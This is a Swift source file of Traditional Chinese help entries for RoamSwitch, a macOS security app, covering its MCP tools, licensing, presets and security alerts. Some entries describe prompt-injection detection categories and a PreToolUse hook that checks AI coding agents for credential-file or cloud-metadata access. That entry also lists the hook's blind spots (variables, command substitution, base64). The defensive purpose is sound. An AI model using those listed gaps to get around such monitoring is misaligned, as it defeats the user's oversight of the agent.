暴力破解記錄與最近的 SSH 登入；唯讀）、`get_runtime_threat_status`、`get_incident_timeline`（圍堵事件時間軸）、`run_container_image_scan`（透過 docker save 讀取一個本機 Alpine、Debian 或 Ubuntu 映像，將其中的套件與其發行版和版本對應的 CVE 對照表比對；沒有對照表的發行版和版本會回答為未涵蓋；不會在映像內執行任何東西；唯讀）、`run_container_version_check`（將正在執行的容器的上游版本（nginx 的 NGINX_VERSION）與上游專案公開的安全公告核對；只讀取 docker 的輸出，其他環境變數會被丟棄；唯讀）、`get_detection_coverage`（列出 RoamSwitch 能偵測與無法偵測的攻擊手法，唯讀）、`get_network_history`（網路歷史學習）、`get_system_timeline`（每天記錄監聽連接埠、Homebrew 套件和主要設定檔的雜湊，並顯示變化，唯讀）、`get_privilege_escalation_paths`（以呼叫者的身分執行已安裝的 PathScope，回傳帳號提升為 root 的途徑，唯讀）、`get_access_log_report`（以呼叫者的身分執行已安裝的 AccessScope，回傳在可讀取的網站伺服器、SSH 和驗證記錄中發現的攻擊，唯讀）、`get_link_guard_status`（連結保護的模式、生效位置、允許和額外封鎖清單以及最近 7 天的封鎖，唯讀）、`get_vpn_status`（在不受信任網路上使用 VPN 的設定，此處看不到通道是否真的已連線）、`verify_fim`（對呼叫者能讀取的關鍵系統檔案重新計算雜湊，並與已儲存的基準比較，唯讀）、`run_package_cve_scan`、`run_package_cve_scan_languages`、`run_active_vuln_scan`（僅對 127.0.0.1 進行非破壞性探測）、`run_npm_audit_signatures`（與 npm 登錄庫通訊，僅限 Pro 且需主動啟用），以及 `get_app_help`（本知識庫）。
                • 程序執行記錄（Pro，唯讀）：`search_exec_events`（搜尋啟動事件）和 `get_process_tree`（某程序的祖先與後代）。
                • 資源：4 份文件（`roamswitch://docs/features`、`roamswitch://docs/alerts-and-messages`、`roamswitch://docs/settings-guide`、`roamswitch://docs/troubleshooting`）、5 個技能（`roamswitch://skills/<名稱>`：供 AI 代理逐步判斷連接埠異常通知、主動掃描與套件 CVE 的結果、勒索軟體與事件時間軸，並收尾結果的流程）和 31 份威脅簡報（`roamswitch://threat-briefs/<組織>`：國家級攻擊者資料，並對應 RoamSwitch 的相關功能）。共 40 項資源。
                • 其他唯讀工具：`get_ransomware_entropy_guard_status`（以熵為基礎的大量加密警示，以及您從該防護中排除的程式和資料夾）、`get_browser_credential_watch_status`（其他程式讀取瀏覽器密碼和 Cookie 儲存區的記錄，以及您已停止的通知）、`get_sensor_audit_results`（從已配對的 RoamSwitch Sensor 取回的稽核結果，不會主動要求稽核）、`get_vulnerability_scan_history`（主動掃描的每個探測最近一次在哪個連接埠執行及其結果）。
                • audit_url_safety 的網路檢查：預設下，`audit_url_safety` 只在這台 Mac 上分析，不傳送任何內容（`networkChecks` 為 `disabled`）。在連結檢查視窗（惡意軟體防護 →「🔗 手動檢查連結…」；預設關閉）中開啟「讓 AI 工具（MCP 的 audit_url_safety）也檢查重新導向目標和電子郵件的 DNS」後，對 AI 交來的連結會做與該視窗相同的檢查：沿重新導向傳送 HEAD 要求（最多 5 跳，每跳連線 3 秒、傳輸 3 秒，不讀取頁面內文，不帶 Cookie 和 Referer，不經過代理）、讀取 TLS 憑證的起始日期，以及對電子郵件地址查詢 MX、SPF、DMARC。它絕不連線到本機迴路、私有、連結本機、CGNAT、唯一本機或雲端中繼資料位址（重新導向到這些位址時會停止追蹤，並由 `redirectBlockedReason` 說明原因），並限制為每分鐘 10 次、URL 最長 2048 個字元、每次呼叫 30 秒。由於位址由 AI 決定，URL 本身就可能送達其中所指的主機，只有在您接受這一點時才開啟。
                • 暫停的處理程序與已停止的清單：`get_canary_status` 還會列出偵測之後由輔助程式保持暫停的處理程序（`pausedProcesses`：PID、名稱、路徑、暫停時間、原因和解除方法）。該清單僅 root 可讀，因此由正在執行的 RoamSwitch 應用程式（Pro）回答；應用程式沒有回答時，`available` 為 false，空清單並不表示沒有暫停的處理程序。`get_guard_status`（`ransomwareEntropyGuard` 項目）和 `get_ransomware_entropy_guard_status` 會顯示您從勒索軟體防護中排除的程式和資料夾（`userExcludedFolders`），`get_guard_status` 還會顯示您為週期性通訊和瀏覽器憑證存取停止的通知（`userExclusions`）。這些都是唯讀的：修改要在應用程式中輸入管理員密碼進行，不能透過 MCP 完成。讀取不了的清單會明確標示（`unreadable`、`userExclusionsUnreadable`、`userExcludedFoldersUnreadable` 為 true），這與空清單不同。
                • 呼叫記錄：每次 `tools/call` 都會記入 `~/Library/Application Support/RoamSwitch/mcp_tool_call_log.jsonl`（權限 0600，保留最新 2000 次）：時間、工具名稱、參數名稱（不記錄值）、呼叫如何結束以及耗時。從未結束的呼叫保持為 `started`。其中的內容不會傳送到任何地方。
                • 語言：回答依應用程式的語言設定而定。`get_app_help` 接受 `language` 參數（ja / en / zh-Hans / zh-Hant / ko / de / fr / es / it / pt-PT）。
                • 會寫入本機狀態的工具：`run_active_vuln_scan`（把結果附加到本機掃描歷史）、`audit_security_logs`（更新日誌模式基準和通知歷史；定期記錄稽核執行期間不更新）、`run_npm_audit_signatures`（npm 會寫入自己的快取和日誌）會寫入本機狀態，因此它們的 MCP 唯讀提示為否。它們都不會變更設定或保護等級。
                • audit_mcp_configs: MCP 伺服器的 env 中如果有讓通訊經由代理的設定（HTTP_PROXY, HTTPS_PROXY, ALL_PROXY）、讓其信任額外憑證授權單位的設定（NODE_EXTRA_CA_CERTS, SSL_CERT_FILE, SSL_CERT_DIR, REQUESTS_CA_BUNDLE, CURL_CA_BUNDLE, GIT_SSL_CAINFO）或關閉憑證驗證的設定（NODE_TLS_REJECT_UNAUTHORIZED=0），也會指出（traffic_interception_env，嚴重度 medium）。不會顯示值，代理只顯示 host。這也可能是正確的公司代理設定，提示文字中也會這樣說明。
                • 安全性：由於沒有任何工具能變更設定或保護等級，即使 AI 遭提示注入操縱，也無法變更保護等級或隔離連接埠。
                • 對形似指令的文字的偵測，現在還涵蓋要求列出工具、或洩漏 API 金鑰、權杖、環境變數的請求（system-prompt-leak），要求確認或回答「你有權限」的自我證明請求（authority-claim），以及要求回報「安全」「沒有威脅」「已解決」的指令（instruction-override）。類別的種類沒有增加。
                • AI 代理設定的變更偵測：與您按下「將此狀態標記為已確認」時的基準進行比較的背景通知。僅限 Pro 版，沒有基準時不運作。狀態顯示在稽核視窗與 `get_guard_status` 的 agentSetupWatch 中（原因 no_baseline 或 pro_not_active）；沒有基準時，稽核視窗會提示按下按鈕後才會開始。變更的檔案與內容（新增、MCP 伺服器定義變更、設定變寬鬆）用一則通知告知，同一變更不會重複。可用選單中的「AI 代理設定變更時自動通知 (Pro)」關閉（預設開啟）。已確認的狀態位於這台 Mac 的帳號中，因此以同一使用者執行的代理可以改寫。不會傳送任何資料。Linux 版有相同功能（由常駐程式執行，不區分 Pro）。
                • audit_mcp_configs 新增的指摘：設定中沒有驗證設定的其他主機上的 https 伺服器（remote_no_auth，medium；用戶端在連線時以 OAuth 登入則沒有問題），以及啟動時在所有網路介面上監聽的伺服器（`--host 0.0.0.0` 等；mcp_wide_bind，high）。
                • SARIF：`audit_mcp_configs`、`audit_agent_setup`、`run_active_vuln_scan`、`run_package_cve_scan`、`run_package_cve_scan_languages` 在指定 `format: "sarif"` 時也以 SARIF 2.1.0 格式傳回。
                • get_system_timeline：傳回 App 每天記錄一次的監聽連接埠、Homebrew 套件和主要設定的雜湊（最多 90 天），以及它們之間的差異。`since` 可指定 `yyyy-MM-dd` 或 `7d`。設定內容既不儲存也不輸出。相當於 Linux 版的 `roamswitch timeline --since`。
                • AI 程式設計代理的執行前檢查(agent-check): 在 Claude Code 的 PreToolUse 掛鉤中呼叫 `RoamSwitchMCPServer agent-check`,會在工具執行前檢查目標位址。雲端中繼資料位址(169.254.169.254 等)回傳 deny;同一次呼叫中同時有憑證檔案(.ssh、.aws、.env 等),以及這台 Mac 網路之外的目標時回傳 ask。迴路位址、私有位址和沒有可回報內容的呼叫不輸出任何內容並以結束碼 0 結束,因此代理本身的權限確認照常運作。`--print-hook-config` 只顯示可貼上的設定範例,不會修改設定。這是偵測的輔助,不是攔阻的牆:指令稿檔案內部、變數、命令替換、拆開指定的命令和 base64 都看不到,不解析名稱,也不連線網路。記錄(`~/Library/Application Support/RoamSwitch/agent_check_log.jsonl`)只保留工具名稱和原因鍵,不保留值。
                """,
                recommendation: "設定方式請參見 faq_mcp_setup。您可以用日常語言提問，例如「幫我用 RoamSwitch 確認一下我的 Mac 現在安不安全」或「這則通知是什麼意思？」"
            ),
            LocalizedEntry(
                id: "feat_license_pro_tier",
                title: "Pro 永久授權（單次購買，最多 2 台 Mac）",
                summary: "Pro 是一次性購買的永久授權（¥2,980 / $19.99），最多可用於 2 台 Mac。以 Ed25519 簽署的授權權杖會在裝置端驗證，因此啟用後 Pro 也能離線運作。",
                details: """
                • Pro 功能：選單中標示 (Pro) 的自動防禦（勒索軟體誘餌檔案偵測、XProtect 連動斷網、未知連接埠自動封鎖與開發伺服器隔離、ARP 詐騙自動封鎖、閘道 ARP/NDP 固定、VPN 隧道、BadUSB 與 USB 儲存裝置防護、網頁與郵件保護、DNS 威脅防護、連結保護、Bluetooth 自動關閉、ClickFix 防護、自動啟動註冊監控、Docker 風險偵測、重要檔案竄改監控、定期日誌審計）、即時威脅通知、巡邏警告與排程掃描、日誌 CSV 匯出等。
                • 授權類型：Pro 永久授權（2 台 Mac）與 Team 永久授權（5 台 Mac）。
                • 啟用方式：從「💎 啟用 / 購買 Pro 版…」輸入授權金鑰（ROAM-XXXX-…）。伺服器核發的簽署權杖會以應用程式內建的公開金鑰驗證，並儲存於 Keychain。
                • 解除授權：從授權視窗操作，會從這台 Mac 移除授權並釋放伺服器上的名額（即使網路請求失敗，本機解除授權仍一定會生效）。
                • 授權過期時：Pro 專屬防護會自動關閉，VPN 隧道與連接埠隔離也會被解除。
                """,
                recommendation: "若需要自動圍堵、即時防禦與巡邏警告，可考慮升級 Pro。更換 Mac 時，請先在舊機上解除授權，再於新機上啟用。"
            ),
            LocalizedEntry(
                id: "feat_protection_presets",
                title: "設定預設(輕量、均衡、標準安全、最高安全)",
                summary: "選單頂部的「設定預設」可一次切換自動防禦的開關與數項檢查間隔。這是 Pro 版功能。啟用 Pro 後，初始設定為「均衡」，並會提議一次「標準安全」。",
                details: """
                • 四種設定：「輕量」將常駐資源佔用降到最低，保留基本偵測。「均衡」在資源佔用與安全性之間取得平衡，與出廠預設值幾乎相同(唯一差異是家目錄中自動啟動檔案的掃描間隔為 300 秒，而非 60 秒)。「標準安全」是不考慮資源佔用的標準設定，包含程序執行記錄、檔案開啟程序記錄、ClickFix 自動隔離與較短的檢查間隔。「最高安全」會開啟所有可以設定的保護，包括會增加誤報、導致工作中斷或向外通訊的項目。
                • 免費版：選單顯示「設定預設 (Pro)…」，點擊後開啟授權視窗，不會變更任何設定。
                • 新安裝的 Mac：啟用 Pro 後的設定為「均衡」。已在使用 Pro 的 Mac 更新後數值不變(選單顯示「預設設定」)。
                • 啟用 Pro 後會提議一次「標準安全」(「套用標準安全」或「維持均衡」)。變更項目的清單與選擇預設時的確認相同。不會提議「最高安全」，只有您在選單中親自選擇時才會套用。移除授權後重新加入，或授權到期後重新認證，不會再次提議。
                • 寫入之前，只會出現一次列出變更項目的確認，不會出現各個防護的單獨確認。「最高安全」的確認會逐行列出會增加誤報、導致工作中斷、向外通訊或隔離網路的項目。
                • 還原：子選單中的「還原套用……」會把最近一次套用恢復為套用之前的值(只能還原一次，無法回到更早的一次)。
                • 只要手動變更了一項，選單就會顯示「自訂」。
                • 預設不會變更的內容：網路信任設定(已登記的網路、外出時的保護等級、手動指定)、允許清單、監看資料夾、SSH 門檻、VPN、Sensor 配對與事件轉送。完全取用磁碟等權限無法透過預設授予，缺少的項目會在套用後列出。
                • 隔離(Air-Gap)期間不會套用。請先透過選單中的「解除 Air-Gap 隔離」解除。
                • MCP：`get_guard_status` 中的 `preset` 可讀取目前的預設(`selected`、`matches`、`lockedByLicense`、`differsFromSelected`)。MCP 無法變更。
                """,
                recommendation: "想節省資源選「輕量」，日常使用選「均衡」，想加強偵測選「標準安全」。選擇「最高安全」前，請逐行閱讀確認內容。"
            ),
        ]
    }

    // MARK: - Alerts: network, devices, links

    private static func alertsZhHantNetwork() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "alert_arp_spoofing",
                title: "⚠️ ARP 詐騙（中間人攻擊）警告",
                summary: "顯示於偵測到您網路上有裝置疑似冒充路由器（閘道）以竊聽或竄改流量時。",
                details: """
                • 原因：攻擊者傳送偽造的 ARP 回覆，讓您的流量經過他們（中間人攻擊）。當閘道 IP 不變但 MAC 位址突然改變時即會偵測到。路由器重新開機或 Mesh Wi-Fi 換手也可能造成此現象。
                • 自動防禦：在最大鎖定並啟用「偵測到 ARP 欺騙（網路冒充）時自動封鎖 (Pro)」的情況下，會立即進行氣隙圍堵。其他等級則僅發出通知，選單會顯示「偵測到 ARP 詐騙 — 立即全部斷網」。
                """,
                recommendation: """
                1. 立即停止在此網路上輸入密碼、進行付款或處理工作流量。
                2. 若在公共 Wi-Fi 或任何不熟悉的網路上，請從選單選擇「立即全部斷網」或直接關閉 Wi-Fi。
                3. 若需要網路連線，請改用行動熱點分享或 VPN 隧道等安全連線。
                4. 只有在確定是誤判時（例如剛重新啟動住家路由器）才繼續使用該網路。
                """
            ),
            LocalizedEntry(
                id: "alert_evil_twin_ssid",
                title: "⚠️ 偵測到可能為邪惡雙胞胎的 Wi-Fi 網路",
                summary: "顯示於您加入的 Wi-Fi 名稱（SSID）與過去使用過的網路極為相似時，可能是惡意的假冒基地台（邪惡雙胞胎）。",
                details: """
                • 原因：攻擊者架設一個名稱與合法網路僅差一兩個字元的假基地台以誘騙使用者。網路歷史學習（feat_network_history_guard）會根據與已學習名稱的編輯距離，以及不同的閘道硬體來判斷。
                • 誤判控制：較短的名稱，以及由同一閘道硬體廣播的額外 SSID 不會觸發此警告。
                • 自動防禦：僅發出通知。作為未註冊網路，會套用外出預設保護等級。
                """,
                recommendation: """
                1. 請勿在此 Wi-Fi 上登入或輸入個人資訊。
                2. 確認正式的網路名稱（店內或辦公室的公告），若不相符請立即中斷連線。
                3. 若必須繼續使用，請連接 VPN 隧道。
                """
            ),
            LocalizedEntry(
                id: "alert_unencrypted_wifi",
                title: "⚠️ 已連上未加密的 Wi-Fi",
                summary: "顯示於您加入一個沒有密碼或加密（WPA2 / WPA3）的開放 Wi-Fi，或老舊的 WEP 網路時。",
                details: """
                • 原因：無線連線未加密，附近任何人都能擷取流量。
                • 自動防禦：若該網路未註冊，外出預設保護（初始為最大鎖定）會封鎖連入連線與共享服務。
                """,
                recommendation: """
                1. 若可能，請連接 VPN 隧道，或改用行動熱點分享等受信任的連線。
                2. 避免在非 HTTPS 的網站上登入或輸入個人資訊。
                3. 在選單中確認保護等級為最大鎖定。
                """
            ),
            LocalizedEntry(
                id: "alert_port_anomaly",
                title: "🚨 已自動封鎖未知的監聽連接埠",
                summary: "顯示於某個先前未曾對外開放的程式開始在 0.0.0.0 上向區域網路開放連接埠，且已自動封鎖外部存取時（若封鎖未成功，會顯示「偵測到未知的監聽連接埠（封鎖失敗）」）。",
                details: """
                • 原因：開發伺服器啟動（Next.js、Vite、Python、Docker）、LocalSend 或 Syncthing 等區域網路接收應用程式首次啟動，或是後門程式／惡意程式開始監聽。
                • 自動防禦：pf 只會封鎖外部存取（Mac 本機與 localhost 仍可使用）。macOS 系統常駐程式不在此列。
                """,
                recommendation: """
                1. 請確認通知中顯示的程序名稱、PID 與連接埠是否為您所認得（也可在「外部公開連接埠」中查看）。
                2. 若是您自己的伺服器或區域網路接收應用程式，可用通知中的「允許」按鈕或從連接埠稽核畫面允許，往後就會持續生效。
                3. 開發伺服器建議改以 `127.0.0.1` 綁定後重新啟動，較為安全。
                4. 若不認得，請維持封鎖狀態、結束該程序，並執行安全稽核與病毒掃描。
                """
            ),
            LocalizedEntry(
                id: "alert_exposed_database",
                title: "🚨 未經驗證的資料庫服務已對外公開",
                summary: "顯示於預設常無驗證機制的服務（Redis、MongoDB、Memcached、Elasticsearch）在沒有防火牆保護的情況下對區域網路公開時。",
                details: """
                • 原因：資料庫或後端服務以 0.0.0.0 啟動，而目前的保護等級允許連入連線。同一網路上的任何人都可能讀取或寫入資料。
                • 自動防禦：發出通知（Pro），同一連接埠不會重複通知。
                """,
                recommendation: """
                1. 將該服務的監聽位址改為 `127.0.0.1`，或啟用驗證機制。
                2. 若無法立即修正，可在「外部公開連接埠」中開啟該連接埠並選擇「🛡️ 連接埠安全漏洞診斷…」→「執行外部隔離」。
                3. 在公共網路上請使用最大鎖定。
                """
            ),
            LocalizedEntry(
                id: "alert_unapproved_keyboard",
                title: "⚠️ 偵測到未經核准的鍵盤／BadUSB 連線",
                summary: "當一個不在允許清單中的新 USB 鍵盤（或偽裝成鍵盤的裝置，如改造的傳輸線）被接上，且其按鍵輸入在核准前已被封鎖時所顯示的通知與核准視窗。",
                details: """
                • 原因：接上新的外接鍵盤或擴充座，或是像 Rubber Ducky 這類按鍵注入裝置。
                • 自動防禦：只有該裝置的按鍵輸入會被封鎖（其他鍵盤仍可正常使用）。「⚠️ 偵測到未知 USB 裝置 / 鍵盤」視窗會要求核准。
                """,
                recommendation: """
                1. 若這是您自行接上、信任的鍵盤，請點選「信任並允許」。它會被加入允許清單並啟用輸入功能。
                2. 若您不認得該裝置，或是在沒有接上任何東西的情況下出現此通知，請點選「拒絕並保持攔截」並拔除該裝置。
                """
            ),
            LocalizedEntry(
                id: "alert_scripted_keyboard",
                title: "🚨 這個鍵盤呈現自動化（腳本）輸入的跡象",
                summary: "顯示於等待核准的鍵盤以人類無法達到的過快且過於均勻的間隔傳送按鍵時，極有可能是自動化指令注入（BadUSB 攻擊）。",
                details: """
                • 原因：Rubber Ducky、Flipper Zero、Arduino / Digispark 等裝置嘗試以高速輸入預先寫好的指令。判斷方式為按鍵節奏分析：累積至少 5 次間隔後，平均值為 12 毫秒以下，或 45 毫秒以下且非常均勻。
                • 自動防禦：該裝置的按鍵輸入在核准前就已被封鎖，從未送達 Mac。此警告只是為您的判斷提供額外證據。
                """,
                recommendation: """
                1. 請務必在核准視窗中選擇「拒絕並保持攔截」。
                2. 立即拔除該裝置，並確認它的來源（撿到的隨身碟、他人贈送的傳輸線等）。
                3. 為求謹慎，請執行安全稽核並檢查自動啟動註冊項目。
                """
            ),
            LocalizedEntry(
                id: "alert_untrusted_usb",
                title: "🔒 USB 儲存裝置已以唯讀方式掛載 / 🔌 已退出未獲允許的 USB 儲存裝置",
                summary: "顯示於一個不在允許清單中的 USB 隨身碟或外接硬碟被接上，並因系統延伸功能未執行而以唯讀方式掛載等待您核准，或已被退出時。",
                details: """
                • 原因：接上了未註冊的儲存裝置。此機制可防止資料竊取與惡意檔案被帶入。
                • 自動防禦：顯示「是否允許 USB 儲存裝置「…」？」對話框，在您回答之前不會掛載（系統延伸功能未執行時，以唯讀方式重新掛載）。若選擇「退出」，會退出裝置並發出「已退出未獲允許的 USB 儲存裝置」通知。
                """,
                recommendation: """
                1. 若是您自己的裝置，請選擇「允許讀寫」或「以唯讀方式允許」。它會被加入允許清單，下次接上時會自動套用。
                2. 若不認得該裝置，請選擇「退出」。
                3. 您可稍後在「USB / BadUSB 防護設定…」中變更允許清單。
                """
            ),
            LocalizedEntry(
                id: "alert_malware_usb",
                title: "🚨 在 USB 儲存裝置上偵測到惡意軟體",
                summary: "顯示於 USB 儲存裝置以讀寫方式連接前所執行的 ClamAV 掃描，發現感染檔案時。",
                details: """
                • 原因：USB 隨身碟中存在感染檔案。
                • 自動防禦：立即退出該磁碟區，避免 Mac 本機遭受感染。
                """,
                recommendation: """
                1. 請在另一個安全的環境中重新格式化或清除該磁碟機後再使用。
                2. 執行 ClamAV 快速掃描或資料夾掃描，確認 Mac 本機沒有遭到感染。
                """
            ),
            LocalizedEntry(
                id: "alert_link_guard_blocked",
                title: "🛑 連結保護：連線已被封鎖",
                summary: "顯示於連結保護自動封鎖了與疑似詐騙或釣魚網站的連線時（收錄於威脅情資，或屬於品牌仿冒）。",
                details: """
                • 原因：來自郵件或社群媒體的連結、廣告或應用程式，嘗試連往已知的詐騙網域。
                • 自動防禦：無論使用何種瀏覽器或應用程式，系統延伸功能會捨棄該連線，或由 hosts 備援機制將該網域解析為 0.0.0.0。
                """,
                recommendation: """
                1. 若非您所預期的連線，不需要進一步處理，但請勿在該頁面輸入任何資訊。
                2. 若誤封鎖了您需要使用的合法網站，可使用通知中的「本次允許（5 分鐘）」。
                """
            ),
            LocalizedEntry(
                id: "alert_link_guard_warn_hold",
                title: "⚠️ 連結保護：連線暫停中",
                summary: "在警告模式下，當與疑似品牌仿冒或詐騙網站的連線因等待您決定是否允許而被暫停時，顯示的通知與最前端面板。",
                details: """
                • 原因：連往觸發警告的網域（子網域仿冒、高風險 TLD 等）。
                • 自動防禦：該連線會暫停，等待您的回應。若約 8 秒內沒有回應則會被封鎖（故障關閉）。此結果不會被快取，因此下次連線仍會再次詢問。您實際做出的選擇則會被記住。
                """,
                recommendation: """
                1. 若這是您刻意開啟且信任的網站，請選擇「允許」。
                2. 若不認得該連線或不確定，請選擇「封鎖」或直接等待（將會自動被封鎖）。
                3. 若是誤封鎖，重新載入頁面即可再次詢問。
                """
            ),
            LocalizedEntry(
                id: "alert_dangerous_url",
                title: "🛑 危險連結／疑似釣魚（連結安全性診斷）",
                summary: "顯示於連結安全性診斷（或 `audit_url_safety`）判定某網址因同形異義字、偽造子網域、高風險 TLD 等因素而危險時。",
                details: """
                • 檢查項目：同形異義字（Punycode）、模仿知名企業的子網域、常見於釣魚攻擊的 TLD、明文 HTTP、直接使用 IP 位址等。
                • 分數：低於 50 分為危險；50 至 79 分為需注意。
                """,
                recommendation: """
                1. 請勿開啟該連結。
                2. 刪除該訊息，若適用可回報給安全負責人員。
                """
            ),
            LocalizedEntry(
                id: "alert_helper_disconnected",
                title: "⚠️ 輔助工具未連線",
                summary: "顯示於無法與特權輔助工具（RoamSwitchHelper）建立 XPC 通訊時。",
                details: """
                • 原因：「登入項目與延伸功能」中未核准背景執行、macOS 更新後輔助工具停止運作，或應用程式不在「應用程式」資料夾中（例如位於下載項目或磁碟映像檔內）。
                • 影響：需要 root 權限的操作（切換保護等級、氣隙圍堵、DNS 設定、重要檔案監控等）都無法執行。
                """,
                recommendation: """
                1. 在選單中選擇「⚠️ 批准輔助工具…」以開啟核准步驟。
                2. 前往「系統設定」→「一般」→「登入項目與延伸功能」，在「允許在背景中執行」中開啟 RoamSwitchHelper。
                3. 確認 RoamSwitch 位於「應用程式」資料夾中。
                4. 若仍無法解決，請依照 faq_helper_troubleshooting 的步驟處理。
                """
            ),
            LocalizedEntry(
                id: "alert_score_drop",
                title: "⚠️ Mac 安全性下降警告",
                summary: "當安全分數低於 80 分，或有 4 個以上項目未通過時，由自主巡邏發出的通知 (Pro)。",
                details: """
                • 原因：設定或環境的變化，例如關閉 FileVault 或防火牆、公開了危險的連接埠，或某項防護被停用。
                • 判斷條件：分數低於 80，或未通過項目達 4 個以上。
                • 通知頻率：狀態不變期間，不會在每次啟動或每 4 小時的診斷時重複通知。出現新的未通過項目、分數低於上次通知時，或每天一次時才會通知。狀態恢復後重新計算。
                """,
                recommendation: """
                1. 從選單選擇「開啟綜合診斷報告…」（或使用 MCP 工具 `get_security_report`）。
                2. 依照顯示的修正步驟，逐一處理標示 ⚠️ 的項目。
                """
            ),
            LocalizedEntry(
                id: "alert_exposed_software",
                title: "⚠️ 容易遭利用且尚未修復的漏洞",
                summary: "診斷項目「容易被利用的漏洞 (已安裝的軟體)」新變為未通過時，以及相同狀態持續滿一天時發出的通知（通知為 Pro；Free 版會留在通知歷史中）。",
                details: """
                • 原因：透過 Homebrew 安裝的套件或 PHP 中，仍有 CISA 已確認遭利用 (KEV) 的漏洞，或 EPSS 達 90% 以上的漏洞，且版本在受影響範圍內。
                • 檢查間隔：每小時一次。出現新漏洞時，以及相同漏洞持續存在時（每天一次）發出。
                """,
                recommendation: """
                1. 請在選單的「開啟綜合診斷報告…」（或 MCP 的 `get_security_report`）的「容易被利用的漏洞 (已安裝的軟體)」中確認通知裡的名稱。
                2. 透過 Homebrew 安裝的軟體，請在終端機執行 `brew upgrade` 更新。不是透過 Homebrew 安裝的 PHP，請重新安裝。
                """
            ),
        ]
    }

    // MARK: - Alerts: malware, containment, audit

    private static func alertsZhHantMalware() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "alert_quarantined_download",
                title: "🚨 已隔離危險的下載檔案",
                summary: "顯示於從瀏覽器、Mail 或聊天應用程式儲存的檔案中含有威脅，並已移至隔離區時（若移動失敗，會顯示「隔離失敗」）。",
                details: """
                • 原因：下載的檔案中含有惡意軟體、木馬程式、反向殼等。
                • 自動防禦：移至 `~/Library/Application Support/RoamSwitch/Quarantine/`，使其無法執行。若是靜態特徵碼檢查標記但 ClamAV 未命中，通知會提及可能為誤判。
                """,
                recommendation: """
                1. 若隔離成功，該檔案已無法執行。
                2. 開啟「📦 管理隔離檔案…」，若不認得該檔案，選擇「徹底刪除」。
                3. 只有在確定為誤判時，才使用「還原」或「排除並還原」。
                4. 若隔離失敗，請手動刪除通知中顯示路徑的檔案。
                """
            ),
            LocalizedEntry(
                id: "alert_eicar_test_signature",
                title: "🧪 偵測到 EICAR 測試簽章（無害）— 僅記錄於通知歷史",
                summary: "說明用來測試防毒軟體的無害 EICAR 測試檔如何被處理：由於並非真正的威脅，不會顯示橫幅，也不會被隔離或封鎖，只會被記錄於通知歷史。",
                details: """
                • 適用範圍：無論是網頁與郵件保護、ClamAV 的快速／資料夾掃描，或巡邏的排程掃描皆是如此。
                • 行為：該檔案會維持原狀。「偵測到 EICAR 測試簽章（無害）」會被記錄於「🔔 通知歷史…」中。
                • 原因：若對非威脅發出警告橫幅，將會淹沒真正重要的警示。
                """,
                recommendation: """
                1. 不需要任何處理。若您是為了測試而放置該檔案，確認結果後可將其刪除。
                2. 您可以透過檢查通知歷史中是否有此記錄，來確認掃描功能是否正常運作。
                """
            ),
            LocalizedEntry(
                id: "alert_pickle_model",
                title: "⚠️ 偵測到 Pickle 格式的 AI 模型下載",
                summary: "顯示於下載 `.pkl` / `.pickle` / `.pt` 格式的 AI 模型檔時。Pickle 格式只要被載入就可能執行任意程式碼。",
                details: """
                • 原因：從 Hugging Face、Civitai 等下載了模型檔。
                • 自動防禦：僅發出警告（不會隔離該檔案）。
                """,
                recommendation: """
                1. 除非來自受信任的官方來源，否則請勿載入該模型。
                2. 若有可能，請改用相同模型的 `.safetensors` 或 `.gguf` 格式。
                """
            ),
            LocalizedEntry(
                id: "alert_ransomware_activity",
                title: "🚨 【緊急自動防護】已封鎖勒索軟體活動",
                summary: "當誘餌（canary）檔案遭修改、刪除或重新命名，並已觸發氣隙圍堵、拒絕來自外部的共享連線與暫停可疑程序時，所顯示的緊急通知與緊急視窗。",
                details: """
                • 原因：類似勒索軟體的程序試圖加密或破壞您使用者資料夾中的檔案（或執行模擬測試）。
                • 自動防禦：切斷所有流量並關閉 Wi-Fi 無線電、拒絕來自外部的 SMB / 螢幕共享連線，並暫停（SIGSTOP）可疑程序。緊急視窗會顯示斷網是否成功、可疑程序，以及可能受影響的檔案。隔離期間遠端登入（SSH）不會停止，由 pf 的全面封鎖丟棄來自其他裝置的連線。
                • 「偵測到類似勒索軟體的寫入，已隔離網路」（確認切斷之前為「偵測到疑似勒索軟體的活動」）通知（由熵分析等檢查寫入模式的規則觸發）：在此版本中，這些規則不會停止任何程序。只會切斷網路並發出通知，因此寫入檔案的程序可能仍在執行。上述暫停適用於誘餌檔案偵測。
                """,
                recommendation: """
                1. 儲存目前正在編輯的檔案，並結束所有可疑的應用程式。
                2. 在「活動監視器」中查看 CPU 或磁碟寫入異常飆升的程序，並強制結束任何您不認得的程序。
                3. 檢查可能受影響的檔案，以及您的備份（Time Machine 等）。
                4. 確認安全後，從緊急視窗解除圍堵（網路會恢復、暫停的程序會恢復執行、誘餌檔案也會重新產生）。
                """
            ),
            LocalizedEntry(
                id: "alert_runtime_threat_airgap",
                title: "🚨 XProtect 偵測到惡意軟體 — 已自動斷網",
                summary: "顯示於 Apple 的 XProtect / XProtect Remediator 判定某檔案為惡意軟體，且 XProtect 連動自動斷網已啟動氣隙圍堵時的緊急視窗與通知。",
                details: """
                • 原因：Apple 的惡意軟體引擎判定您下載或執行的檔案為惡意。
                • 自動防禦：切斷所有流量、關閉 Wi-Fi 無線電，並切斷已建立的連線。XProtect 判定屬於高可信度，因此不會在 10 分鐘後自動恢復：完全切斷最長 1 小時後轉入降級模式（阻擋新的對外連線），直到您解除。會記錄偵測到的程序、類別與 Apple 的偵測訊息。
                """,
                recommendation: """
                1. 找出您剛下載或執行的檔案或應用程式並將其刪除。
                2. 執行 ClamAV 掃描與安全稽核，並檢查自動啟動註冊（LaunchAgent）是否有可疑項目。
                3. 確認安全後，從緊急視窗解除圍堵。
                4. 也可透過 MCP 工具 `get_runtime_threat_status` 查看狀態。
                """
            ),
            LocalizedEntry(
                id: "alert_gatekeeper_block",
                title: "🛡️ Gatekeeper 已封鎖未簽署應用程式的執行",
                summary: "macOS Gatekeeper 封鎖了沒有簽署或公證的應用程式啟動的記錄。不會發出通知，只保留在通知歷史中（每次執行開發工具都會出現，且無法從內容判斷）。不會自動斷網。",
                details: """
                • 原因：您嘗試開啟從網際網路下載的未簽署應用程式，或您自己開發中的建置版本。
                • 自動防禦：無（僅保留在通知歷史中）。只有在 XProtect 實際偵測到惡意軟體時，才會啟動 XProtect 連動斷網。
                """,
                recommendation: """
                1. 若您認得該應用程式（例如是自己的建置版本），不需要進一步處理。
                2. 若不認得，請以「檢查檔案/應用程式安全性…」確認簽署者，若有可疑之處請刪除。
